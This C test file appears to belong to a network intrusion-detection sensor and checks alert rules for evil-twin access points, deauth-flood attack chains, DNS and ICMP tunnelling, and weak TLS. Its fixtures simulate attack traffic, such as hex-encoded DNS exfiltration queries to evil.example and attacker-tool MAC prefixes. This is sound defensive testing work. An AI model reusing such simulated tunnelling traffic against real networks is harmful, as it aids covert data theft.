    static sloth_state_t s; seed_state(&s);
    prox_pair(&s, "Roadside");
    s.beacon_aps[1].rssi_min_60s = -80;
    s.beacon_aps[1].rssi_max_60s = -50;
    s.gnss_hist = &h;

    prox_gnss_fix(&h, now - 5, 1, 1.0);           /* at the threshold */
    alerts_update(&s);
    ASSERT_EQ(find_alert(&s, ALERT_TYPE_EVIL_TWIN_PROXIMITY), -1);

    alerts_clear();
    prox_gnss_fix(&h, now - 5, 1, 0.99);          /* just under it */
    alerts_update(&s);
    ASSERT(find_alert(&s, ALERT_TYPE_EVIL_TWIN_PROXIMITY) >= 0);

    alerts_clear();
    prox_gnss_fix(&h, now - 58, 1, 12.0);         /* inside the window */
    alerts_update(&s);
    ASSERT_EQ(find_alert(&s, ALERT_TYPE_EVIL_TWIN_PROXIMITY), -1);

    alerts_clear();
    prox_gnss_fix(&h, now - 62, 1, 12.0);         /* just outside it */
    alerts_update(&s);
    ASSERT(find_alert(&s, ALERT_TYPE_EVIL_TWIN_PROXIMITY) >= 0);

    /* A fix stamped after "now" is a clock that stepped, not a drive in
     * this window; it suppresses nothing. */
    alerts_clear();
    prox_gnss_fix(&h, now + 3600, 1, 12.0);
    alerts_update(&s);
    ASSERT(find_alert(&s, ALERT_TYPE_EVIL_TWIN_PROXIMITY) >= 0);

    /* Any fix in the window counts, not the oldest or the newest: the
     * sensor stood, drove, and stood again inside one minute. */
    alerts_clear();
    memset(&h, 0, sizeof(h));
    for (int i = 0; i < 3; i++) {
        h.fixes[i].ts        = now - 30 + 10 * i;
        h.fixes[i].mode      = 3;
        h.fixes[i].has_speed = 1;
        h.fixes[i].speed     = i == 1 ? 12.0 : 0.0;
    }
    h.fix_n = h.fix_head = 3;
    alerts_update(&s);
    ASSERT_EQ(find_alert(&s, ALERT_TYPE_EVIL_TWIN_PROXIMITY), -1);
}

/* Two OPEN BSSIDs under one name are not a pair rule_evil_twin reports
 * (multi-vendor public hotspots; there is no secret to defend), so a
 * swing on one of them has nothing to corroborate.
 *
 * Mutation (2026-11-11): the OPEN test dropped from
 * twin_pair_is_candidate; the proximity assertion went red. */
static void test_evil_twin_proximity_open_pair_is_no_candidate(void) {
    alerts_clear();
    sloth_state_t s; seed_state(&s);
    add_beacon(&s, "Airport-Free", PROX_REAL,  "OPEN");
    add_beacon(&s, "Airport-Free", PROX_ROGUE, "OPEN");
    s.beacon_aps[1].rssi_min_60s = -80;
    s.beacon_aps[1].rssi_max_60s = -50;
    alerts_update(&s);
    ASSERT_EQ(find_alert(&s, ALERT_TYPE_EVIL_TWIN), -1);
    ASSERT_EQ(find_alert(&s, ALERT_TYPE_EVIL_TWIN_PROXIMITY), -1);
}

/* An attributed pair reports the swing of its accused half only (#189,
 * 2026-11-12): the impostor getting louder corroborates the EVIL_TWIN
 * row; the original getting louder is a client walking past it.
 *
 * Attributed two ways the ladder knows: an attacker-tool OUI, and the
 * chain's taint. Then the real half of the first pair joins a second,
 * unattributed pair under the same name, and its swing counts again:
 * twin_has_candidate asks every pair, not the first.
 *
 * Mutation (2026-11-12): the twin_choose_sides() test removed from
 * twin_has_candidate; the first two blocks counted 2 rows each. With
 * `return 0` for `continue` on an attributed real half, the third block
 * lost its row. */
static void test_evil_twin_proximity_only_the_accused_half(void) {
    uint8_t real[6] = {0xa8,0xbb,0xcc,0x01,0x02,0x03};
    uint8_t esp[6]  = {0x24,0x0a,0xc4,0x44,0x55,0x66};   /* Espressif */
    uint8_t copy[6] = {0x3c,0x52,0xa1,0x01,0x02,0x03};
    uint8_t third[6] = {0x00,0x11,0x22,0x33,0x44,0x55};
    char want[40];

    alerts_clear();
    static sloth_state_t s; seed_state(&s);
    add_beacon(&s, "CorpWiFi", real, "WPA2");
    add_beacon(&s, "CorpWiFi", esp,  "WPA2");
    for (int k = 0; k < 2; k++) {
        s.beacon_aps[k].rssi_min_60s = -80;
        s.beacon_aps[k].rssi_max_60s = -55;
    }
    alerts_update(&s);
    ASSERT_EQ(prox_count(&s), 1);
    int idx = find_alert(&s, ALERT_TYPE_EVIL_TWIN_PROXIMITY);
    ASSERT(idx >= 0);
    if (idx >= 0)
        ASSERT(strstr(s.alerts[idx].key, "twin-prox:24:0a:c4:44:55:66") != NULL);

    /* The taint, on a pair with no tool OUI: the copy is accused. */
    alerts_clear();
    static sloth_state_t t; seed_state(&t);
    add_beacon(&t, "CorpWiFi", real, "WPA2");
    add_beacon(&t, "CorpWiFi", copy, "WPA2");
    for (int k = 0; k < 2; k++) {
        t.beacon_aps[k].rssi_min_60s = -80;
        t.beacon_aps[k].rssi_max_60s = -55;
    }
    alerts_update(&t);
    ASSERT_EQ(prox_count(&t), 2);       /* unattributed: either half */
    alerts_clear();
    evil_twin_taint_mark_for_test(copy);
    alerts_update(&t);
    ASSERT_EQ(prox_count(&t), 1);
    idx = find_alert(&t, ALERT_TYPE_EVIL_TWIN_PROXIMITY);
    snprintf(want, sizeof(want), "twin-prox:3c:52:a1:01:02:03");
    ASSERT(idx >= 0 && strstr(t.alerts[idx].key, want) != NULL);
    evil_twin_taint_clear();

    /* The real half of the Espressif pair is also half of an
     * unattributed one (two vendors, one band, different vendor IEs). */
    alerts_clear();
    add_beacon(&s, "CorpWiFi", third, "WPA2");
    s.beacon_aps[0].fp.vendor_ies_hash = 0x1111u;
    s.beacon_aps[2].fp.vendor_ies_hash = 0x2222u;
    alerts_update(&s);
    snprintf(want, sizeof(want), "twin-prox:a8:bb:cc:01:02:03");
    int found = 0;
    for (int k = 0; k < s.alert_count; k++)
        if (s.alerts[k].type == ALERT_TYPE_EVIL_TWIN_PROXIMITY &&
            strstr(s.alerts[k].key, want) != NULL) found = 1;
    ASSERT_EQ(found, 1);
}

/* ── Evil-twin Phase 4: attack-chain correlation ──────────── */

/* Recent deauth flood targeting the SSID's "real" half AND a
 * same-cipher twin sibling → CRIT EVIL_TWIN with twin-chain key,
 * detail "attack-in-progress", and the rogue BSSID marked tainted. */
static void test_evil_twin_attack_chain_fires_crit(void) {
    alerts_clear();
    sloth_state_t s; seed_state(&s);
    uint8_t real[6] = {0xa8,0xbb,0xcc,0x01,0x02,0x03};
    uint8_t twin[6] = {0x11,0x22,0x33,0x44,0x55,0x66};
    add_beacon(&s, "Cafe-Net", real, "WPA2");
    add_beacon(&s, "Cafe-Net", twin, "WPA2");
    uint8_t client[6] = {0x99,0x99,0x99,0x99,0x99,0x99};
    add_deauth_flood_full(&s, client, real, 7, 20);
    s.deauth_victims[0].flood_last = time(NULL);  /* inside the 5s window */

    alerts_update(&s);

    /* twin-chain CRIT alert is present */
    int found_chain = 0;
    for (int k = 0; k < s.alert_count; k++) {
        if (s.alerts[k].type != ALERT_TYPE_EVIL_TWIN) continue;
        if (strstr(s.alerts[k].key, "twin-chain:Cafe-Net") == NULL) continue;
        found_chain = 1;
        ASSERT_EQ((int)s.alerts[k].sev, (int)ALERT_SEV_CRIT);
        ASSERT(strstr(s.alerts[k].detail, "attack-in-progress") != NULL);
        ASSERT(strstr(s.alerts[k].detail, "real=a8:bb:cc:01:02:03") != NULL);
        ASSERT(strstr(s.alerts[k].detail, "twin=11:22:33:44:55:66") != NULL);
        break;
    }
    ASSERT_EQ(found_chain, 1);

    /* twin BSSID is now tainted; real BSSID is NOT. */
    ASSERT_EQ(evil_twin_bssid_is_tainted(twin), 1);
    ASSERT_EQ(evil_twin_bssid_is_tainted(real), 0);
}

/* Stale deauth (older than 5s) — chain alert does not fire even
 * though the twin pair is present and flood=1. */
static void test_evil_twin_attack_chain_stale_deauth_no_fire(void) {
    alerts_clear();
    sloth_state_t s; seed_state(&s);
    uint8_t real[6] = {0xa8,0xbb,0xcc,0x01,0x02,0x03};
    uint8_t twin[6] = {0x11,0x22,0x33,0x44,0x55,0x66};
    add_beacon(&s, "Cafe-Net", real, "WPA2");
    add_beacon(&s, "Cafe-Net", twin, "WPA2");
    uint8_t client[6] = {0x99,0x99,0x99,0x99,0x99,0x99};
    add_deauth_flood_full(&s, client, real, 7, 20);
    s.deauth_victims[0].flood = 0;
    s.deauth_victims[0].flood_last = time(NULL) - 60;  /* well outside 5s */

    alerts_update(&s);

    for (int k = 0; k < s.alert_count; k++) {
        ASSERT(strstr(s.alerts[k].key, "twin-chain:") == NULL);
    }
    ASSERT_EQ(evil_twin_bssid_is_tainted(twin), 0);
}

/* Deauth targets a BSSID with no twin sibling — chain alert does
 * not fire (DEAUTH_FLOOD itself still fires from the existing rule). */
static void test_evil_twin_attack_chain_no_twin_no_fire(void) {
    alerts_clear();
    sloth_state_t s; seed_state(&s);
    uint8_t solo[6] = {0xa8,0xbb,0xcc,0x01,0x02,0x03};
    add_beacon(&s, "Solo-Net", solo, "WPA2");
    uint8_t client[6] = {0x99,0x99,0x99,0x99,0x99,0x99};
    add_deauth_flood_full(&s, client, solo, 7, 20);
    s.deauth_victims[0].flood_last = time(NULL);

    alerts_update(&s);
    for (int k = 0; k < s.alert_count; k++) {
        ASSERT(strstr(s.alerts[k].key, "twin-chain:") == NULL);
    }
    ASSERT_EQ(evil_twin_bssid_is_tainted(solo), 0);
}

/* Twin pair present but flood=0 (deauth count below threshold) →
 * no chain alert. The flood flag is the trigger, not raw presence. */
static void test_evil_twin_attack_chain_no_flood_no_fire(void) {
    alerts_clear();
    sloth_state_t s; seed_state(&s);
    uint8_t real[6] = {0xa8,0xbb,0xcc,0x01,0x02,0x03};
    uint8_t twin[6] = {0x11,0x22,0x33,0x44,0x55,0x66};
    add_beacon(&s, "Cafe-Net", real, "WPA2");
    add_beacon(&s, "Cafe-Net", twin, "WPA2");
    uint8_t client[6] = {0x99,0x99,0x99,0x99,0x99,0x99};
    add_deauth_flood_full(&s, client, real, 7, 20);
    s.deauth_victims[0].flood      = 0;           /* never met threshold */
    s.deauth_victims[0].flood_last = 0;

    alerts_update(&s);
    for (int k = 0; k < s.alert_count; k++) {
        ASSERT(strstr(s.alerts[k].key, "twin-chain:") == NULL);
    }
}

/* Symmetry — deauth targeting the OTHER half of the pair flips which
 * BSSID gets marked tainted. The rule doesn't pre-assume "first AP =
 * real"; the deauth target tells us which side is being defended. */
static void test_evil_twin_attack_chain_reverse_direction(void) {
    alerts_clear();
    sloth_state_t s; seed_state(&s);
    uint8_t real[6] = {0xa8,0xbb,0xcc,0x01,0x02,0x03};
    uint8_t twin[6] = {0x11,0x22,0x33,0x44,0x55,0x66};
    add_beacon(&s, "Cafe-Net", real, "WPA2");
    add_beacon(&s, "Cafe-Net", twin, "WPA2");
    /* Deauth target is `twin` this time — by the rule's logic, that
     * makes `twin` the "real" half being defended and `real` the rogue. */
    uint8_t client[6] = {0x99,0x99,0x99,0x99,0x99,0x99};
    add_deauth_flood_full(&s, client, twin, 7, 20);
    s.deauth_victims[0].flood_last = time(NULL);

    alerts_update(&s);
    ASSERT_EQ(evil_twin_bssid_is_tainted(real), 1);
    ASSERT_EQ(evil_twin_bssid_is_tainted(twin), 0);
}

/* Tainted BSSID expires after EVIL_TWIN_TAINT_TTL_SECS. We can't easily
 * fake the system clock without restructuring the tracker, so this test
 * exercises the boundary by directly poking the stored timestamp via the
 * clear/mark API surface. We simulate "long ago" via the clear-after-fire
 * path and a fresh tracker lookup. */
static void test_evil_twin_taint_clear_drops_entries(void) {
    alerts_clear();
    sloth_state_t s; seed_state(&s);
    uint8_t real[6] = {0xa8,0xbb,0xcc,0x01,0x02,0x03};
    uint8_t twin[6] = {0x11,0x22,0x33,0x44,0x55,0x66};
    add_beacon(&s, "Cafe-Net", real, "WPA2");
    add_beacon(&s, "Cafe-Net", twin, "WPA2");
    uint8_t client[6] = {0x99,0x99,0x99,0x99,0x99,0x99};
    add_deauth_flood_full(&s, client, real, 7, 20);
    s.deauth_victims[0].flood_last = time(NULL);
    alerts_update(&s);
    ASSERT_EQ(evil_twin_bssid_is_tainted(twin), 1);

    evil_twin_taint_clear();
    ASSERT_EQ(evil_twin_bssid_is_tainted(twin), 0);
}

/* #109: the taint is stamped from alerts_update's clock and must be
 * aged by the same clock. Before the fix evil_twin_bssid_is_tainted()
 * read libc directly, so under an injected clock a fresh mark was
 * already years old and never matched — and in production an NTP step
 * aged the TTL by the size of the step. WALL0 sits years from the real
 * clock so a reader that mixes the two cannot pass by luck. */
static time_t g_tt_wall;
static time_t tt_wall(void) { return g_tt_wall; }

static void test_taint_ttl_honours_test_clock(void) {
    evil_twin_taint_clear();
    const time_t WALL0 = (time_t)1500000000;
    uint8_t rogue[6] = {0x02,0x11,0x22,0x33,0x44,0x55};
    g_tt_wall = WALL0;
    sloth_clock_test_set(NULL, tt_wall);

    evil_twin_taint_mark_for_test(rogue);
    ASSERT_EQ(evil_twin_bssid_is_tainted(rogue), 1);

    /* Inside the TTL, including its last second (<=). */
    g_tt_wall = WALL0 + EVIL_TWIN_TAINT_TTL_SECS;
    ASSERT_EQ(evil_twin_bssid_is_tainted(rogue), 1);

    /* One second past it: gone, with no real time elapsed. */
    g_tt_wall = WALL0 + EVIL_TWIN_TAINT_TTL_SECS + 1;
    ASSERT_EQ(evil_twin_bssid_is_tainted(rogue), 0);

    /* The chain rule's own mark goes through the same clock: a mark
     * made by alerts_update() at WALL0 ages identically. */
    alerts_clear();
    sloth_state_t s; seed_state(&s);
    uint8_t real[6] = {0xa8,0xbb,0xcc,0x01,0x02,0x03};
    uint8_t twin[6] = {0x11,0x22,0x33,0x44,0x55,0x66};
    add_beacon(&s, "Cafe-Net", real, "WPA2");
    add_beacon(&s, "Cafe-Net", twin, "WPA2");
    uint8_t client[6] = {0x99,0x99,0x99,0x99,0x99,0x99};
    add_deauth_flood_full(&s, client, real, 7, 20);
    g_tt_wall = WALL0;
    s.deauth_victims[0].flood_last = WALL0;
    alerts_update(&s);
    ASSERT_EQ(evil_twin_bssid_is_tainted(twin), 1);
    g_tt_wall = WALL0 + EVIL_TWIN_TAINT_TTL_SECS + 1;
    ASSERT_EQ(evil_twin_bssid_is_tainted(twin), 0);

    sloth_clock_test_set(NULL, NULL);
    evil_twin_taint_clear();
    alerts_clear();
}

/* #95: the alert engine marks from the main loop while the probe
 * thread queries via eapol_log.c. Two markers churn distinct BSSIDs
 * through the table (forcing eviction, plus an occasional clear) while
 * two readers query. Every marked BSSID has identical halves; a reader
 * that asks for a BSSID whose halves differ is asking for something no
 * one ever marked, so a yes can only come from a torn slot. Under the
 * sanitize/TSan jobs the unlocked version is also a reported race.
 * Assertions stay on this thread: the runner's counters are not
 * thread-safe. */
#define TAINT_RACE_ITERS 20000

typedef struct {
    int id;
    int phantom_hits;   /* reader: never-marked BSSID reported tainted */
    int ops;
} taint_race_arg_t;

static void taint_race_bssid(uint8_t out[6], unsigned hi, unsigned lo) {
    out[0] = 0x02; out[1] = (uint8_t)hi; out[2] = (uint8_t)lo;
    out[3] = 0x02; out[4] = (uint8_t)hi; out[5] = (uint8_t)lo;
}

static void *taint_race_marker(void *p) {
    taint_race_arg_t *a = p;
    for (int i = 0; i < TAINT_RACE_ITERS; i++) {
        uint8_t b[6];
        taint_race_bssid(b, (unsigned)(a->id * 0x40 + (i & 0x3f)),
                         (unsigned)(i >> 6));
        evil_twin_taint_mark_for_test(b);
        if (i % 4096 == 4095) evil_twin_taint_clear();
        a->ops++;
    }
    return NULL;
}

static void *taint_race_reader(void *p) {
    taint_race_arg_t *a = p;
    for (int i = 0; i < TAINT_RACE_ITERS; i++) {
        uint8_t b[6];
        unsigned hi = (unsigned)(i & 0x7f), lo = (unsigned)(i >> 7);
        taint_race_bssid(b, hi, lo);
        (void)evil_twin_bssid_is_tainted(b);
        b[4] ^= 0x40;   /* halves now differ: never marked by anyone */
        if (evil_twin_bssid_is_tainted(b)) a->phantom_hits++;
        a->ops++;
    }
    return NULL;
}

static void test_evil_twin_taint_concurrent_mark_query(void) {
    evil_twin_taint_clear();
    pthread_t th[4];
    taint_race_arg_t args[4];
    memset(args, 0, sizeof(args));
    for (int i = 0; i < 4; i++) {
        args[i].id = i;
        ASSERT_EQ(pthread_create(&th[i], NULL,
                                 i < 2 ? taint_race_marker : taint_race_reader,
                                 &args[i]), 0);
    }
    for (int i = 0; i < 4; i++) ASSERT_EQ(pthread_join(th[i], NULL), 0);
    for (int i = 0; i < 4; i++) ASSERT_EQ(args[i].ops, TAINT_RACE_ITERS);
    ASSERT_EQ(args[2].phantom_hits, 0);
    ASSERT_EQ(args[3].phantom_hits, 0);

    /* The table is still coherent afterwards: exactly MAX entries fit,
     * and one more evicts exactly one. */
    evil_twin_taint_clear();
    uint8_t b[6];
    for (unsigned i = 0; i <= EVIL_TWIN_TAINT_MAX; i++) {
        taint_race_bssid(b, 0xf0, i);
        evil_twin_taint_mark_for_test(b);
    }
    int live = 0;
    for (unsigned i = 0; i <= EVIL_TWIN_TAINT_MAX; i++) {
        taint_race_bssid(b, 0xf0, i);
        live += evil_twin_bssid_is_tainted(b);
    }
    ASSERT_EQ(live, EVIL_TWIN_TAINT_MAX);
    taint_race_bssid(b, 0xf0, EVIL_TWIN_TAINT_MAX);
    ASSERT_EQ(evil_twin_bssid_is_tainted(b), 1);
    evil_twin_taint_clear();
}

/* ── Phase 6 end-to-end attack chain ────────────────────── */

/* The 5 acceptance criteria from the original copilot issue, exercised
 * in one scenario:
 *   1. Same-cipher diff-OUI twin pair        → twin-fp WARN
 *   2. Vendor-IE fingerprint hashes differ    → escalates to CRIT
 *   3. RSSI swing on the twin side ≥ 15 dBm  → EVIL_TWIN_PROXIMITY
 *   4. Deauth flood on real BSSID            → twin-chain CRIT + taint
 *   5. Clean baseline (single AP, no twin)   → no false fires
 *
 * We need scope a twins_snapshot here too — the alerts engine only
 * exercises Phases 1-4, but the materialised episode (Phase 5) is part
 * of the contract operators see. */

#include "twins.h"

static void test_e2e_full_attack_chain(void) {
    alerts_clear();
    sloth_state_t s; seed_state(&s);

    /* Phase 1/2: twin pair, diff OUI, distinct vendor-IE hashes. */
    uint8_t real[6] = {0xa8,0xbb,0xcc,0x01,0x02,0x03};
    uint8_t twin[6] = {0x00,0x13,0x37,0x44,0x55,0x66};  /* Hak5 OUI bonus */
    add_beacon(&s, "Cafe-Net", real, "WPA2");
    add_beacon(&s, "Cafe-Net", twin, "WPA2");
    s.beacon_aps[0].signal_dbm        = -75;
    s.beacon_aps[1].signal_dbm        = -40;
    s.beacon_aps[0].fp.vendor_ies_hash = 0xfeedfaceu;
    s.beacon_aps[1].fp.vendor_ies_hash = 0xdeadbeefu;
    /* Phase 3: twin side has a 25 dBm RSSI swing. */
    s.beacon_aps[1].rssi_min_60s = -70;
    s.beacon_aps[1].rssi_max_60s = -45;
    /* Phase 4: deauth flood on the real BSSID inside the 5s window. */
    uint8_t client[6] = {0x99,0x99,0x99,0x99,0x99,0x99};
    add_deauth_flood_full(&s, client, real, 7, 20);
    s.deauth_victims[0].flood_last = time(NULL);

    alerts_update(&s);
    twins_snapshot(&s);

    /* Acceptance 1+2: a CRIT EVIL_TWIN under twin-fp (hash mismatch
     * already escalated this branch). */
    int found_fp = 0;
    for (int k = 0; k < s.alert_count; k++) {
        if (s.alerts[k].type != ALERT_TYPE_EVIL_TWIN) continue;
        if (strncmp(s.alerts[k].key, "twin-fp:", 8) != 0) continue;
        ASSERT_EQ((int)s.alerts[k].sev, (int)ALERT_SEV_CRIT);
        found_fp = 1;
        break;
    }
    ASSERT_EQ(found_fp, 1);

    /* Acceptance 3: proximity alert on the twin BSSID. */
    int found_prox = 0;
    for (int k = 0; k < s.alert_count; k++) {
        if (s.alerts[k].type != ALERT_TYPE_EVIL_TWIN_PROXIMITY) continue;
        if (strstr(s.alerts[k].key, "twin-prox:00:13:37") == NULL) continue;
        found_prox = 1;
        break;
    }
    ASSERT_EQ(found_prox, 1);

    /* Acceptance 4: chain CRIT + taint on twin BSSID. */
    int found_chain = 0;
    for (int k = 0; k < s.alert_count; k++) {
        if (s.alerts[k].type != ALERT_TYPE_EVIL_TWIN) continue;
        if (strstr(s.alerts[k].key, "twin-chain:Cafe-Net") == NULL) continue;
        ASSERT_EQ((int)s.alerts[k].sev, (int)ALERT_SEV_CRIT);
        ASSERT(strstr(s.alerts[k].detail, "attack-in-progress") != NULL);
        found_chain = 1;
        break;
    }
    ASSERT_EQ(found_chain, 1);
    ASSERT_EQ(evil_twin_bssid_is_tainted(twin), 1);

    /* Phase 5: materialised episode with all flags set. The real AP
     * here is the deauthed one (taint-override pins assignment). */
    ASSERT_EQ(s.twin_episode_count, 1);
    ASSERT(memcmp(s.twin_episodes[0].real_bssid, real, 6) == 0);
    ASSERT(memcmp(s.twin_episodes[0].twin_bssid, twin, 6) == 0);
    ASSERT_EQ(s.twin_episodes[0].attack_in_progress, 1);
    ASSERT_EQ(s.twin_episodes[0].attacker_oui,        1);
    ASSERT_EQ(s.twin_episodes[0].hash_mismatch,       1);
}

/* Acceptance 5: a clean baseline (one AP, no peers, no deauth) yields
 * no evil-twin alerts and no twin episodes. Defends against the chain
 * accidentally firing under realistic conditions. */
static void test_e2e_clean_baseline_no_alerts(void) {
    alerts_clear();
    sloth_state_t s; seed_state(&s);
    uint8_t solo[6] = {0xa8,0xbb,0xcc,0x01,0x02,0x03};
    add_beacon(&s, "Home-Wifi", solo, "WPA2");
    s.beacon_aps[0].signal_dbm = -55;
    alerts_update(&s);
    twins_snapshot(&s);

    for (int k = 0; k < s.alert_count; k++) {
        ASSERT(s.alerts[k].type != ALERT_TYPE_EVIL_TWIN);
        ASSERT(s.alerts[k].type != ALERT_TYPE_EVIL_TWIN_PROXIMITY);
    }
    ASSERT_EQ(s.twin_episode_count, 0);
}

/* ── DNS tunnel ───────────────────────────────────────────── */

static void test_dns_tunnel_fires_on_long_subdomain_burst(void) {
    alerts_clear();
    sloth_state_t s; seed_state(&s);
    /* 20 queries to evil.example, half with a long encoded subdomain. */
    for (int i = 0; i < 20; i++) {
        char qname[80];
        if (i % 2 == 0) {
            /* 32-char hex-encoded label = "tunnel payload". */
            snprintf(qname, sizeof(qname),
                     "abcdef0123456789abcdef0123456789.evil.example");
        } else {
            snprintf(qname, sizeof(qname), "short%d.evil.example", i);
        }
        add_dns_query(&s, "192.168.1.5", qname);
    }
    alerts_update(&s);
    int idx = find_alert(&s, ALERT_TYPE_DNS_TUNNEL);
    ASSERT(idx >= 0);
    ASSERT_EQ((int)s.alerts[idx].sev, (int)ALERT_SEV_CRIT);
}

static void test_dns_tunnel_normal_traffic_no_fire(void) {
    alerts_clear();
    sloth_state_t s; seed_state(&s);
    /* 30 normal queries to one popular parent — no long subdomains. */
    for (int i = 0; i < 30; i++) {
        char qname[64];
        snprintf(qname, sizeof(qname), "a%d.google.com", i);
        add_dns_query(&s, "192.168.1.5", qname);
    }
    alerts_update(&s);
    ASSERT_EQ(find_alert(&s, ALERT_TYPE_DNS_TUNNEL), -1);
}

static void test_dns_tunnel_few_long_no_fire(void) {
    /* Long subdomain count below threshold (8) — silent. */
    alerts_clear();
    sloth_state_t s; seed_state(&s);
    for (int i = 0; i < 20; i++) {
        char qname[80];
        if (i < 3) {
            snprintf(qname, sizeof(qname),
                     "abcdef0123456789abcdef0123456789.example.com");
        } else {
            snprintf(qname, sizeof(qname), "x%d.example.com", i);
        }
        add_dns_query(&s, "192.168.1.5", qname);
    }
    alerts_update(&s);
    ASSERT_EQ(find_alert(&s, ALERT_TYPE_DNS_TUNNEL), -1);
}

/* ── ICMP tunnel (#40) ───────────────────────────────────── */

static void add_icmp_echo(sloth_state_t *s, const char *src, const char *dst,
                          uint16_t payload_len, int is_v6) {
    if (s->icmp_log_count >= MAX_ICMP_LOG) return;
    icmp_log_entry_t *e = &s->icmp_log[s->icmp_log_count++];
    memset(e, 0, sizeof(*e));
    snprintf(e->src, sizeof(e->src), "%s", src);
    snprintf(e->dst, sizeof(e->dst), "%s", dst);
    e->type        = is_v6 ? 128 : 8;   /* echo request */
    e->is_v6       = is_v6 ? 1 : 0;
    e->payload_len = payload_len;
    e->ts          = time(NULL);
}

static void test_icmp_tunnel_fires(void) {
    /* 8 oversized echo requests one pair → covert channel. */
    alerts_clear();
    sloth_state_t s; seed_state(&s);
    for (int i = 0; i < 8; i++)
        add_icmp_echo(&s, "10.0.0.5", "8.8.8.8", (uint16_t)(512 + i), 0);
    alerts_update(&s);
    int idx = find_alert(&s, ALERT_TYPE_ICMP_TUNNEL);
    ASSERT(idx >= 0);
    ASSERT_EQ((int)s.alerts[idx].sev, (int)ALERT_SEV_WARN);
}

static void test_icmp_tunnel_small_pings_no_fire(void) {
    /* Interactive ping: 56-byte payloads, well below the 64 B gate. */
    alerts_clear();
    sloth_state_t s; seed_state(&s);
    for (int i = 0; i < 30; i++)
        add_icmp_echo(&s, "10.0.0.5", "8.8.8.8", 56, 0);
    alerts_update(&s);
    ASSERT_EQ(find_alert(&s, ALERT_TYPE_ICMP_TUNNEL), -1);
}

static void test_icmp_tunnel_single_large_ping_no_fire(void) {
    /* One large diagnostic ping (ping -s 1400) is below the volume
     * threshold — no alert. */
    alerts_clear();
    sloth_state_t s; seed_state(&s);
    add_icmp_echo(&s, "10.0.0.5", "8.8.8.8", 1400, 0);
    alerts_update(&s);
    ASSERT_EQ(find_alert(&s, ALERT_TYPE_ICMP_TUNNEL), -1);
}

static void test_icmp_tunnel_spread_across_pairs_no_fire(void) {
    /* Oversized echoes to many distinct hosts (e.g. an MTU sweep) never
     * concentrate on one pair, so no single bucket reaches threshold. */
    alerts_clear();
    sloth_state_t s; seed_state(&s);
    for (int i = 0; i < 12; i++) {
        char dst[46];
        snprintf(dst, sizeof(dst), "8.8.8.%d", i);
        add_icmp_echo(&s, "10.0.0.5", dst, 900, 0);
    }
    alerts_update(&s);
    ASSERT_EQ(find_alert(&s, ALERT_TYPE_ICMP_TUNNEL), -1);
}

static void test_icmp_tunnel_v6_fires(void) {
    alerts_clear();
    sloth_state_t s; seed_state(&s);
    for (int i = 0; i < 8; i++)
        add_icmp_echo(&s, "fe80::1", "fe80::2", 800, 1);
    alerts_update(&s);
    ASSERT(find_alert(&s, ALERT_TYPE_ICMP_TUNNEL) >= 0);
}

static void test_icmp_tunnel_detail_keeps_full_v6_addrs(void) {
    /* The detail string bounds each address with %.45s to give the
     * compiler a provable read length (#58). 45 is the longest an IPv6
     * literal can be, so a real address must survive whole — this is the
     * assertion that catches a precision set too low. */
    const char *src = "2001:0db8:85a3:0000:0000:8a2e:0370:7334";
    const char *dst = "fdff:ffff:ffff:ffff:ffff:ffff:255.255.255.255";  /* 45 */
    ASSERT_EQ((int)strlen(dst), 45);

    alerts_clear();
    sloth_state_t s; seed_state(&s);
    for (int i = 0; i < 8; i++)
        add_icmp_echo(&s, src, dst, 800, 1);
    alerts_update(&s);

    int idx = find_alert(&s, ALERT_TYPE_ICMP_TUNNEL);
    ASSERT(idx >= 0);
    ASSERT(strstr(s.alerts[idx].detail, src) != NULL);
    ASSERT(strstr(s.alerts[idx].detail, dst) != NULL);
    /* And the tail survived too — the whole record fits in 256. */
    ASSERT(strstr(s.alerts[idx].detail, "ICMP covert channel") != NULL);
}

/* ── Weak TLS ────────────────────────────────────────────── */

static void add_tls(sloth_state_t *s, const char *src, const char *dst,
                     const char *host, const char *ver) {
    if (s->tls_log_count >= MAX_TLS_LOG) return;
    tls_log_entry_t *e = &s->tls_log[s->tls_log_count++];
    memset(e, 0, sizeof(*e));
    snprintf(e->src,     sizeof(e->src),     "%s", src);
    snprintf(e->dst,     sizeof(e->dst),     "%s", dst);
    snprintf(e->host,    sizeof(e->host),    "%s", host);
    snprintf(e->tls_ver, sizeof(e->tls_ver), "%s", ver);
    e->ts = time(NULL);
}

static void test_weak_tls_tls10_fires(void) {
    alerts_clear();
    sloth_state_t s; seed_state(&s);
    add_tls(&s, "10.0.0.5", "1.2.3.4", "legacy.example", "TLS 1.0");
    alerts_update(&s);
    int idx = find_alert(&s, ALERT_TYPE_WEAK_TLS);
    ASSERT(idx >= 0);
    ASSERT_EQ((int)s.alerts[idx].sev, (int)ALERT_SEV_WARN);
}

static void test_weak_tls_sslv3_fires(void) {
    alerts_clear();
    sloth_state_t s; seed_state(&s);
    add_tls(&s, "10.0.0.5", "1.2.3.4", "legacy.example", "SSL 3.0");
    alerts_update(&s);
    ASSERT(find_alert(&s, ALERT_TYPE_WEAK_TLS) >= 0);
}

static void test_weak_tls_tls13_no_fire(void) {
    alerts_clear();
    sloth_state_t s; seed_state(&s);
    add_tls(&s, "10.0.0.5", "1.2.3.4", "modern.example", "TLS 1.3");
    alerts_update(&s);
    ASSERT_EQ(find_alert(&s, ALERT_TYPE_WEAK_TLS), -1);
}

static void test_weak_tls_tls12_no_fire(void) {
    alerts_clear();
    sloth_state_t s; seed_state(&s);
    add_tls(&s, "10.0.0.5", "1.2.3.4", "modern.example", "TLS 1.2");
    alerts_update(&s);
    ASSERT_EQ(find_alert(&s, ALERT_TYPE_WEAK_TLS), -1);
}

/* ── NO_MONITOR_MODE ─────────────────────────────────────── */

static void add_iface(sloth_state_t *s, const char *name, iface_mode_t mode) {
    iface_stat_t *f = &s->ifaces[s->iface_count++];
    memset(f, 0, sizeof(*f));
    snprintf(f->name, sizeof(f->name), "%s", name);
    f->mode = mode;
}

static void test_no_monitor_mode_fires_when_no_monitor_iface(void) {
    alerts_clear();
    sloth_state_t s; seed_state(&s);
    add_iface(&s, "eth0",   IFACE_MODE_ETHER);
    add_iface(&s, "wlan0",  IFACE_MODE_WIFI);        /* managed, not monitor */
    add_iface(&s, "docker0", IFACE_MODE_ETHER);
    alerts_update(&s);
    int idx = find_alert(&s, ALERT_TYPE_NO_MONITOR_MODE);
    ASSERT(idx >= 0);
    ASSERT_EQ((int)s.alerts[idx].sev, (int)ALERT_SEV_WARN);
    ASSERT_STR(s.alerts[idx].title, "NO_MONITOR_MODE");
}

static void test_no_monitor_mode_no_fire_when_monitor_present(void) {
